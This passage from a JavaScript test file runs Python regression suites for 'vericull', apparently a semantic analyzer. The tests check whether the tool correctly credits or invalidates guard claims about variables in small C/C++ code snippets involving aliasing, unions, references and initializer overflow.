    and is_cred(cm(s3_fval, "d == 1", lang="cpp")["claim_results"][1])
)

# M4: Inline asm output operand bound to guarded local d invalidates!
s4_asm = 'void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; __asm__("" : "+r"(d)); note(d); }\\n'
res["r32_m4_asm_output_operand_invalidates"] = is_abs(cm(s4_asm, "d == 1")["claim_results"][1])

# M5: (long long)0x1p63 overflows LLONG_MAX -> refused under BOTH 1 and 0; (long long)0x1p62 credited!
s5_bad_1 = "enum { E = ((long long)0x1p63 == 9223372036854775807LL) };\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s5_bad_0 = "enum { E = ((long long)0x1p63 == 9223372036854775807LL) };\\nvoid note(int);\\nint ok(int x){return x == 0;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s5_ok    = "enum { E = ((long long)0x1p62 == 4611686018427387904LL) };\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r32_m5_float_to_llong_2p63_refused_2p62_credited"] = (
    is_ref(cm(s5_bad_1, "d == E")["claim_results"][1])
    and is_ref(cm(s5_bad_0, "d == E")["claim_results"][1])
    and is_cred(cm(s5_ok, "d == E")["claim_results"][1])
)

# M6: User-defined ctor with overflowing member initializer refused under BOTH 1 and 0; safe constexpr S():v(1){} credited!
s6_bad_1 = "struct S { int v; S() : v((2147483647 + 1) < 0) {} };\\nstatic const S C{};\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s6_bad_0 = "struct S { int v; S() : v((2147483647 + 1) < 0) {} };\\nstatic const S C{};\\nvoid note(int);\\nint ok(int x){return x == 0;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s6_ok    = "struct S { int v; constexpr S() : v(1) {} };\\nstatic const S C{};\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r32_m6_user_ctor_overflow_refused_safe_credited"] = (
    is_ref(cm(s6_bad_1, "d == C.v", lang="cpp")["claim_results"][1])
    and is_ref(cm(s6_bad_0, "d == C.v", lang="cpp")["claim_results"][1])
    and is_cred(cm(s6_ok, "d == C.v", lang="cpp")["claim_results"][1])
)

# M7: Ended shadow block { int d = 0; } after guard and before sink preserves credit; enclosing shadow invalidates!
s7_end = "void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; { int d = 0; (void)d; } note(d); }\\n"
s7_shd = "void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; { int d = 0; note(d); } }\\n"
res["r32_m7_ended_shadow_scope_preserves_credit"] = (
    is_cred(cm(s7_end, "d == 1")["claim_results"][1])
    and is_abs(cm(s7_shd, "d == 1")["claim_results"][1])
)

# M8: Writing unused helper argument e = 9 preserves guard on d == 1!
s8_un = "void note(int);\\nint ok(int x, int y){ return x == 1; }\\nvoid f(int d, int e){ if(!ok(d, e))return; e = 9; note(d); }\\n"
res["r32_m8_unused_helper_arg_write_preserves_credit"] = is_cred(cm(s8_un, "d == 1")["claim_results"][1])

# M9: Disjoint struct fields (even with unrelated union in TU AND nested s.inner.a vs s.a) preserve credit!
s9_u  = "union Unrel { int u1; int u2; };\\nstruct S { int a; int b; };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(struct S s){ if(!ok(s.a))return; s.b = 9; note(s.a); }\\n"
s9_in = "struct In { int a; int b; };\\nstruct S { int a; struct In inner; };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(struct S s){ if(!ok(s.a))return; s.inner.a = 9; note(s.a); }\\n"
s9_real_u = "union U { int a; int b; };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(union U u){ if(!ok(u.a))return; u.b = 9; note(u.a); }\\n"
res["r32_m9_disjoint_struct_fields_and_nested_paths"] = (
    is_cred(cm(s9_u, "s.a == 1", sink="note(s.a);")["claim_results"][1])
    and is_cred(cm(s9_in, "s.a == 1", sink="note(s.a);")["claim_results"][1])
    and is_abs(cm(s9_real_u, "u.a == 1", sink="note(u.a);")["claim_results"][1])
)

print(json.dumps(res))
`));
  const expectedR32Keys = [
    "r32_m1_cpp_complex_lvalue_invalidates",
    "r32_m2_nested_arrow_member_alias_invalidates",
    "r32_m3_cpp_ref_vs_byval_call_semantics",
    "r32_m4_asm_output_operand_invalidates",
    "r32_m5_float_to_llong_2p63_refused_2p62_credited",
    "r32_m6_user_ctor_overflow_refused_safe_credited",
    "r32_m7_ended_shadow_scope_preserves_credit",
    "r32_m8_unused_helper_arg_write_preserves_credit",
    "r32_m9_disjoint_struct_fields_and_nested_paths",
  ];
  for (const k of expectedR32Keys) {
    assert.equal(out[k], true, `R32 regression failed: ${k}`);
  }
});

test("Phase 18 Review R33 regression suite (R33-M1..M9 & R33-L1 inductive lvalue writes, conditional pointer/member, temp ctor, mutable const method, union ancestor overlap, implicit outer member UB, comma RHS, ref member path, asm input vs output, noexcept ctor)", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

res = {}
def cm(src, needle, lang="cpp", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

def is_cred(r):
    return r["passed"] is False and r["matched_by"] == "interprocedural_inlined_helper_guard"

def is_abs(r):
    return r["passed"] is True and r["matched_by"] == "none"

def is_ref(r):
    return r["passed"] is False and r["matched_by"] == "incomplete_guard_probe_refused"

# M1: Conditional lvalue (b ? *q : e) = 9 invalidates p->a; (b ? c : e) = 9 preserves unescaped local d!
s1_ptr = "struct S{ int a; };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(S *p, int *q, int e, int b){ if(!ok(p->a))return; (b ? *q : e) = 9; note(p->a); }\\n"
s1_disj = "void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d, int c, int e, int b){ if(!ok(d))return; (b ? c : e) = 9; note(d); }\\n"
res["r33_m1_conditional_pointer_alias_invalidates"] = (
    is_abs(cm(s1_ptr, "p->a == 1", sink="note(p->a);")["claim_results"][1])
    and is_cred(cm(s1_disj, "d == 1")["claim_results"][1])
)

# M2: Member of conditional object (b ? d : e).a = 9 invalidates d.a; (b ? d : e).b = 9 preserves d.a!
s2_hit  = "struct S{ int a; int b; };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(S d, S e, int b){ if(!ok(d.a))return; (b ? d : e).a = 9; note(d.a); }\\n"
s2_miss = "struct S{ int a; int b; };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(S d, S e, int b){ if(!ok(d.a))return; (b ? d : e).b = 9; note(d.a); }\\n"
res["r33_m2_member_of_conditional_object"] = (
    is_abs(cm(s2_hit, "d.a == 1", sink="note(d.a);")["claim_results"][1])
    and is_cred(cm(s2_miss, "d.a == 1", sink="note(d.a);")["claim_results"][1])
)

# M3: Braced temporary constructor (void)M{d}; with M(int&) invalidates d; M(int) by-value preserves d!
s3_ref = "struct M{ M(int &r){ r = 9; } };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; (void)M{d}; note(d); }\\n"
s3_val = "struct M{ M(int v){ (void)v; } };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; (void)M{d}; note(d); }\\n"
res["r33_m3_temporary_object_ctor_ref_vs_val"] = (
    is_abs(cm(s3_ref, "d == 1")["claim_results"][1])
    and is_cred(cm(s3_val, "d == 1")["claim_results"][1])
)

# M4: Const method mutating mutable field invalidates s.a while preserving disjoint non-mutable s.b!
s4_mut = "struct S{ mutable int a; int b; void set() const { a = 9; } };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(S s){ if(!ok(s.a))return; s.set(); note(s.a); }\\n"
s4_non = "struct S{ mutable int a; int b; void set() const { a = 9; } };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(S s){ if(!ok(s.b))return; s.set(); note(s.b); }\\n"
s4_ref_esc = "void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ int &r = d; if(!ok(d))return; r = 9; note(d); }\\n"
res["r33_m4_const_method_mutable_field_and_ref_escape"] = (
    is_abs(cm(s4_mut, "s.a == 1", sink="note(s.a);")["claim_results"][1])
    and is_cred(cm(s4_non, "s.b == 1", sink="note(s.b);")["claim_results"][1])
    and is_abs(cm(s4_ref_esc, "d == 1")["claim_results"][1])
)

# M5: Union ancestor overlap u.y.b = 9 invalidates u.x.a; same-branch disjoint u.x.c = 9 preserves u.x.a!
s5_ov  = "struct X{ int a; int c; };\\nstruct Y{ int b; };\\nunion U{ X x; Y y; };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(U u){ if(!ok(u.x.a))return; u.y.b = 9; note(u.x.a); }\\n"
s5_dis = "struct X{ int a; int c; };\\nstruct Y{ int b; };\\nunion U{ X x; Y y; };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(U u){ if(!ok(u.x.a))return; u.x.c = 9; note(u.x.a); }\\n"
res["r33_m5_union_ancestor_overlap_vs_same_branch_disjoint"] = (
    is_abs(cm(s5_ov, "u.x.a == 1", sink="note(u.x.a);")["claim_results"][1])
    and is_cred(cm(s5_dis, "u.x.a == 1", sink="note(u.x.a);")["claim_results"][1])
)

# M6: Implicitly constructed member Bad bad inside Outer C{} (aggregate OR default ctor) refused on UB under 1 & 0, credited when safe!
s6_bad_1 = "struct Bad{ int x; Bad() : x((2147483647 + 1) < 0) {} };\\nstruct Outer{ Bad bad; int v = 1; };\\nstatic const Outer C{};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
s6_bad_0 = "struct Bad{ int x; Bad() : x((2147483647 + 1) < 0) {} };\\nstruct Outer{ Bad bad; int v = 1; };\\nstatic const Outer C{};\\nvoid note(int);\\nint ok(int x){ return x == 0; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
s6_ok    = "struct Good{ int x; constexpr Good() : x(0) {} };\\nstruct Outer{ Good good; int v = 1; };\\nstatic const Outer C{};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
res["r33_m6_implicit_member_ctor_ub_refused_safe_credited"] = (
    is_ref(cm(s6_bad_1, "d == C.v")["claim_results"][1])
    and is_ref(cm(s6_bad_0, "d == C.v")["claim_results"][1])
    and is_cred(cm(s6_ok, "d == C.v")["claim_results"][1])
)

# M7: Built-in comma lvalue ((void)d, e) = 9 preserves d; ((void)e, d) = 9 invalidates d!
s7_keep = "void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d, int e){ if(!ok(d))return; ((void)d, e) = 9; note(d); }\\n"
s7_kill = "void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d, int e){ if(!ok(d))return; ((void)e, d) = 9; note(d); }\\n"
res["r33_m7_comma_discarded_lhs_vs_written_rhs"] = (
    is_cred(cm(s7_keep, "d == 1")["claim_results"][1])
    and is_abs(cm(s7_kill, "d == 1")["claim_results"][1])
)

# M8: Non-const ref arg set(s.b) preserves s.a; set(s.a) invalidates s.a!
s8_keep = "struct S{ int a; int b; };\\nvoid set(int &x){ x = 9; }\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(S s){ if(!ok(s.a))return; set(s.b); note(s.a); }\\n"
s8_kill = "struct S{ int a; int b; };\\nvoid set(int &x){ x = 9; }\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(S s){ if(!ok(s.a))return; set(s.a); note(s.a); }\\n"
res["r33_m8_ref_arg_preserves_member_identity"] = (
    is_cred(cm(s8_keep, "s.a == 1", sink="note(s.a);")["claim_results"][1])
    and is_abs(cm(s8_kill, "s.a == 1", sink="note(s.a);")["claim_results"][1])
)

# M9: Input-only asm "m"(d) (both ": :" AND "::"!) preserves credit; output "+m"(d) invalidates!
s9_in1 = 'void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; __asm__("" : : "m"(d)); note(d); }\\n'
s9_in2 = 'void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; __asm__("" :: "m"(d)); note(d); }\\n'
s9_out = 'void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; __asm__("" : "+m"(d)); note(d); }\\n'
res["r33_m9_asm_input_only_vs_output_operand"] = (
    is_cred(cm(s9_in1, "d == 1", lang="c")["claim_results"][1])
    and is_cred(cm(s9_in2, "d == 1", lang="cpp")["claim_results"][1])
    and is_abs(cm(s9_out, "d == 1", lang="c")["claim_results"][1])
)

# L1: noexcept 0-arg safe constructor credited cleanly!
s10_noex = "struct A{ int v; constexpr A() noexcept : v(1) {} };\\nstatic const A C{};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
res["r33_l1_noexcept_safe_ctor_credited"] = is_cred(cm(s10_noex, "d == C.v")["claim_results"][1])

print(json.dumps(res))
`));
  const expectedR33Keys = [
    "r33_m1_conditional_pointer_alias_invalidates",
    "r33_m2_member_of_conditional_object",
    "r33_m3_temporary_object_ctor_ref_vs_val",
    "r33_m4_const_method_mutable_field_and_ref_escape",
    "r33_m5_union_ancestor_overlap_vs_same_branch_disjoint",
    "r33_m6_implicit_member_ctor_ub_refused_safe_credited",
    "r33_m7_comma_discarded_lhs_vs_written_rhs",
    "r33_m8_ref_arg_preserves_member_identity",
    "r33_m9_asm_input_only_vs_output_operand",
    "r33_l1_noexcept_safe_ctor_credited",
  ];
  for (const k of expectedR33Keys) {
    assert.equal(out[k], true, `R33 regression failed: ${k}`);
  }
});

test("Phase 18 Review R34 regression suite (R34-M1..M10 & R34-L1..L2 casts/GNU cond, multi-root escape vs mutation, ref-arg escape, template/anon mutable, const_cast non-const, partial array_filler, bitfield init, transitive leaf mutable, root-bound paths, CXXDefaultInitExpr, union active member)", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

res = {}
def cm(src, needle, lang="cpp", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

def is_cred(r):
    return r["passed"] is False and r["matched_by"] == "interprocedural_inlined_helper_guard"

def is_abs(r):
    return r["passed"] is True and r["matched_by"] == "none"

def is_ref(r):
    return r["passed"] is False and r["matched_by"] == "incomplete_guard_probe_refused"

# M1: static_cast<int&>(d) = 9 and GNU (d ?: e) = 9 invalidate d; disjoint static_cast<int&>(e) = 9 preserves d!
s1_cast = "void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; static_cast<int&>(d) = 9; note(d); }\\n"
s1_gnu  = "void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d, int e){ if(!ok(d))return; (d ?: e) = 9; note(d); }\\n"
s1_safe = "void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d, int e){ if(!ok(d))return; static_cast<int&>(e) = 9; note(d); }\\n"
res["r34_m1_cast_and_gnu_cond_lvalues"] = (
    is_abs(cm(s1_cast, "d == 1")["claim_results"][1])
    and is_abs(cm(s1_gnu, "d == 1")["claim_results"][1])
    and is_cred(cm(s1_safe, "d == 1")["claim_results"][1])
)

# M2: int *r = &(b ? d : e) before guard + *r = 9 after guard invalidates d; no write preserves d!
s2_hit  = "void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d, int e, int b){ int *r = &(b ? d : e); if(!ok(d))return; *r = 9; note(d); }\\n"
s2_keep = "void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d, int e, int b){ int *r = &(b ? d : e); if(!ok(d))return; (void)*r; note(d); }\\n"
res["r34_m2_conditional_address_escape"] = (
    is_abs(cm(s2_hit, "d == 1")["claim_results"][1])
    and is_cred(cm(s2_keep, "d == 1")["claim_results"][1])
)

# M3: hold(d) before guard + *saved = 9 invalidates d; hold(e) before guard + *saved = 9 preserves d!
s3_hit  = "int *saved;\\nvoid hold(int &x){ saved = &x; }\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ hold(d); if(!ok(d))return; *saved = 9; note(d); }\\n"
s3_keep = "int *saved;\\nvoid hold(int &x){ saved = &x; }\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d, int e){ hold(e); if(!ok(d))return; *saved = 9; note(d); }\\n"
res["r34_m3_pre_guard_ref_arg_escape"] = (
    is_abs(cm(s3_hit, "d == 1")["claim_results"][1])
    and is_cred(cm(s3_keep, "d == 1")["claim_results"][1])
)

# M4: Template Cell<int> mutable field & anonymous union mutable field invalidate!
s4_tmpl = "template<class T> struct Cell { mutable T a; int b; };\\nstruct S { Cell<int> i; void set() const { i.a = 9; } };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(S s){ if(!ok(s.i.a))return; s.set(); note(s.i.a); }\\n"
s4_anon = "struct S { union { mutable int a; }; int b; void set() const { a = 9; } };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(S s){ if(!ok(s.a))return; s.set(); note(s.a); }\\n"
res["r34_m4_template_and_anon_union_mutable"] = (
    is_abs(cm(s4_tmpl, "s.i.a == 1", sink="note(s.i.a);")["claim_results"][1])
    and is_abs(cm(s4_anon, "s.a == 1", sink="note(s.a);")["claim_results"][1])
)

# M5: const method using const_cast<S*>(this)->a = 9 on non-const local S s invalidates s.a!
s5_cc = "struct S { int a; void set() const { const_cast<S*>(this)->a = 9; } };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(S s){ if(!ok(s.a))return; s.set(); note(s.a); }\\n"
res["r34_m5_const_cast_nonconst_receiver_invalidates"] = is_abs(
    cm(s5_cc, "s.a == 1", sink="note(s.a);")["claim_results"][1]
)

# M6: Partial array initialization {{(2147483647+1)<0}, 1} refused under BOTH 1 and 0; safe credited!
s6_bad1 = "struct S { int a[2]; int v; };\\nstatic const S C{{(2147483647 + 1) < 0}, 1};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
s6_bad0 = "struct S { int a[2]; int v; };\\nstatic const S C{{(2147483647 + 1) < 0}, 1};\\nvoid note(int);\\nint ok(int x){ return x == 0; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
s6_ok   = "struct S { int a[2]; int v; };\\nstatic const S C{{0}, 1};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
res["r34_m6_partial_array_filler_ub_refused"] = (
    is_ref(cm(s6_bad1, "d == C.v")["claim_results"][1])
    and is_ref(cm(s6_bad0, "d == C.v")["claim_results"][1])
    and is_cred(cm(s6_ok, "d == C.v")["claim_results"][1])
)

# M7: Bit-field default initializer overflow refused under BOTH 1 and 0; safe bit-field credited!
s7_bad1 = "struct S { int x:2 = ((2147483647 + 1) < 0); int v = 1; };\\nstatic const S C{};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
s7_bad0 = "struct S { int x:2 = ((2147483647 + 1) < 0); int v = 1; };\\nstatic const S C{};\\nvoid note(int);\\nint ok(int x){ return x == 0; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
s7_ok   = "struct S { int x:2 = 1; int v = 1; };\\nstatic const S C{};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
res["r34_m7_bitfield_default_init_ub_refused"] = (
    is_ref(cm(s7_bad1, "d == C.v")["claim_results"][1])
    and is_ref(cm(s7_bad0, "d == C.v")["claim_results"][1])
    and is_cred(cm(s7_ok, "d == C.v")["claim_results"][1])
)

# M8: Reference binding alone (no write, or read-only use of r) preserves guard; r = 9 invalidates!
s8_bind = "void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ int &r = d; if(!ok(d))return; int t = r; (void)t; note(d); }\\n"
s8_wr   = "void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ int &r = d; if(!ok(d))return; r = 9; note(d); }\\n"
res["r34_m8_ref_binding_without_write_preserves_credit"] = (
    is_cred(cm(s8_bind, "d == 1")["claim_results"][1])
    and is_abs(cm(s8_wr, "d == 1")["claim_results"][1])
)

# M9: Transitive mutable leaf path: inner.a mutable vs inner.b non-mutable!
s9_mut  = "struct In { mutable int a; int b; };\\nstruct Out { In inner; void set() const { inner.a = 9; } };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(Out s){ if(!ok(s.inner.a))return; s.set(); note(s.inner.a); }\\n"
s9_keep = "struct In { mutable int a; int b; };\\nstruct Out { In inner; void set() const { inner.a = 9; } };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(Out s){ if(!ok(s.inner.b))return; s.set(); note(s.inner.b); }\\n"
res["r34_m9_transitive_mutable_leaf_path"] = (
    is_abs(cm(s9_mut, "s.inner.a == 1", sink="note(s.inner.a);")["claim_results"][1])
    and is_cred(cm(s9_keep, "s.inner.b == 1", sink="note(s.inner.b);")["claim_results"][1])
)

# M10: Root-bound field suffixes: ok(s.a, t.b) preserves s.a across s.b = 9 and t.a = 9!
s10_sb = "struct S { int a; int b; int c; };\\nvoid note(int, int);\\nint ok(int x, int y){ return x == 1 && y == 2; }\\nvoid f(S s, S t){ if(!ok(s.a, t.b))return; s.b = 9; note(s.a, t.b); }\\n"
s10_ta = "struct S { int a; int b; int c; };\\nvoid note(int, int);\\nint ok(int x, int y){ return x == 1 && y == 2; }\\nvoid f(S s, S t){ if(!ok(s.a, t.b))return; t.a = 9; note(s.a, t.b); }\\n"
s10_sa = "struct S { int a; int b; int c; };\\nvoid note(int, int);\\nint ok(int x, int y){ return x == 1 && y == 2; }\\nvoid f(S s, S t){ if(!ok(s.a, t.b))return; s.a = 9; note(s.a, t.b); }\\n"
res["r34_m10_root_bound_member_suffixes"] = (
    is_cred(cm(s10_sb, "s.a == 1", sink="note(s.a, t.b);")["claim_results"][1])
    and is_cred(cm(s10_ta, "s.a == 1", sink="note(s.a, t.b);")["claim_results"][1])
    and is_abs(cm(s10_sa, "s.a == 1", sink="note(s.a, t.b);")["claim_results"][1])
)

# L1: In-class initializer with empty user ctor S(){} credited cleanly!
s11_def = "struct S { int v = 1; S() {} };\\nstatic const S C{};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
s11_bad = "struct S { int v = ((2147483647 + 1) < 0); S() {} };\\nstatic const S C{};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
res["r34_l1_inclass_init_with_empty_user_ctor"] = (
    is_cred(cm(s11_def, "d == C.v")["claim_results"][1])
    and is_ref(cm(s11_bad, "d == C.v")["claim_results"][1])
)

# L2: Union aggregate init {1} selects active int member v, ignoring inactive Bad member!
s12_u = "struct Bad { int x; Bad() : x((2147483647 + 1) < 0) {} };\\nunion U { int v; Bad bad; };\\nstatic const U C{1};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
res["r34_l2_union_active_member_only"] = is_cred(cm(s12_u, "d == C.v")["claim_results"][1])

print(json.dumps(res))
`));
  const expectedR34Keys = [
    "r34_m1_cast_and_gnu_cond_lvalues",
    "r34_m2_conditional_address_escape",
    "r34_m3_pre_guard_ref_arg_escape",
    "r34_m4_template_and_anon_union_mutable",
    "r34_m5_const_cast_nonconst_receiver_invalidates",
    "r34_m6_partial_array_filler_ub_refused",
    "r34_m7_bitfield_default_init_ub_refused",
    "r34_m8_ref_binding_without_write_preserves_credit",
    "r34_m9_transitive_mutable_leaf_path",
    "r34_m10_root_bound_member_suffixes",
    "r34_l1_inclass_init_with_empty_user_ctor",
    "r34_l2_union_active_member_only",
  ];
  for (const k of expectedR34Keys) {
    assert.equal(out[k], true, `R34 regression failed: ${k}`);
  }
});

test("Phase 18 Review R35 regression suite (R35-M1..M10 & R35-L1 caller array_filler, lambda ref capture, bidirectional ref alias, reinterpret_cast root, const-honest self-alias, top-level CV/ref template parsing, inactive union read, post-sink escape, fully-init record array)", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

res = {}
def cm(src, needle, lang="cpp", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

def is_cred(r):
    return r["passed"] is False and r["matched_by"] == "interprocedural_inlined_helper_guard"

def is_abs(r):
    return r["passed"] is True and r["matched_by"] == "none"

def is_ref(r):
    return r["passed"] is False and r["matched_by"] == "incomplete_guard_probe_refused"

# M1: Partial array init int a[2]={(d=9)}; between guard and sink invalidates d; unrelated e preserves d!
s1_hit  = "void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; int a[2] = {(d = 9)}; (void)a; note(d); }\\n"
s1_keep = "void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d, int e){ if(!ok(d))return; int a[2] = {(e = 9)}; (void)a; note(d); }\\n"
res["r35_m1_caller_partial_array_filler_write"] = (
    is_abs(cm(s1_hit, "d == 1")["claim_results"][1])
    and is_cred(cm(s1_keep, "d == 1")["claim_results"][1])
)

# M2: Lambda by-ref capture [&d](){ d = 9; } invoked between guard and sink invalidates; by-value [d] preserves!
s2_hit  = "void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ auto fn = [&d](){ d = 9; }; if(!ok(d))return; fn(); note(d); }\\n"
s2_keep = "void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ auto fn = [d](){ (void)d; }; if(!ok(d))return; fn(); note(d); }\\n"
res["r35_m2_lambda_ref_capture_escape"] = (
    is_abs(cm(s2_hit, "d == 1")["claim_results"][1])
    and is_cred(cm(s2_keep, "d == 1")["claim_results"][1])
)

# M3: Bidirectional ref alias: int &r = d; guard r, write d = 9 invalidates r; write e = 9 preserves r!
s3_hit  = "void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d, int e){ int &r = d; if(!ok(r))return; d = 9; (void)e; note(r); }\\n"
s3_keep = "void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d, int e){ int &r = d; if(!ok(r))return; e = 9; note(r); }\\n"
res["r35_m3_bidirectional_ref_alias_write"] = (
    is_abs(cm(s3_hit, "r == 1", sink="note(r);")["claim_results"][1])
    and is_cred(cm(s3_keep, "r == 1", sink="note(r);")["claim_results"][1])
)

# M4: reinterpret_cast<S&>(s.a).b = 9 invalidates s.b (cannot synthesize bogus s.a.b)!
s4_hit = "struct S { int a; int b; };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(S s){ if(!ok(s.b))return; reinterpret_cast<S&>(s.a).b = 9; note(s.b); }\\n"
res["r35_m4_reinterpret_cast_invalidates_whole_root"] = is_abs(
    cm(s4_hit, "s.b == 1", sink="note(s.b);")["claim_results"][1]
)

# M5: Const method writing through self-alias pointer *p = 9 invalidates s.a; empty const method preserves!
s5_hit  = "struct S { int a; int *p; S() : a(1), p(&a) {} void set() const { *p = 9; } };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(){ S s; if(!ok(s.a))return; s.set(); note(s.a); }\\n"
s5_keep = "struct S { int a; void noop() const {} };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(S s){ if(!ok(s.a))return; s.noop(); note(s.a); }\\n"
res["r35_m5_const_method_self_alias_ptr_deref"] = (
    is_abs(cm(s5_hit, "s.a == 1", sink="note(s.a);")["claim_results"][1])
    and is_cred(cm(s5_keep, "s.a == 1", sink="note(s.a);")["claim_results"][1])
)

# M6: Top-level CV strip preserves template arg CV: C<int*const> with mutable a never collides with C<int*>!
s6_cv = "template<class T> struct C { int a; };\\ntemplate<> struct C<int*const> { mutable int a; void set() const { a = 9; } };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(C<int*const> s, C<int*> seed){ (void)seed; if(!ok(s.a))return; s.set(); note(s.a); }\\n"
res["r35_m6_template_arg_cv_preserved"] = is_abs(
    cm(s6_cv, "s.a == 1", sink="note(s.a);")["claim_results"][1]
)

# M7: Pointer to const int passed by non-const ref (const int *&x) is mutable pointer -> invalidates p != nullptr; const-ref ptr preserves!
s7_hit  = "void clear(const int *&x){ x = nullptr; }\\nvoid note(const int *);\\nint ok(const int *x){ return x != nullptr; }\\nvoid f(const int *p){ if(!ok(p))return; clear(p); note(p); }\\n"
s7_keep = "void peek(const int * const &x){ (void)x; }\\nvoid note(const int *);\\nint ok(const int *x){ return x != nullptr; }\\nvoid f(const int *p){ if(!ok(p))return; peek(p); note(p); }\\n"
res["r35_m7_pointee_const_vs_pointer_const_ref"] = (
    is_abs(cm(s7_hit, "p != nullptr", sink="note(p);")["claim_results"][1])
    and is_cred(cm(s7_keep, "p != nullptr", sink="note(p);")["claim_results"][1])
)

# M8: Inactive union member read C.b refused under BOTH 1 and 0; active C.v credited!
s8_act  = "union U { int v; int b; };\\nstatic const U C{1};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
s8_in1  = "union U { int v; int b; };\\nstatic const U C{1};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
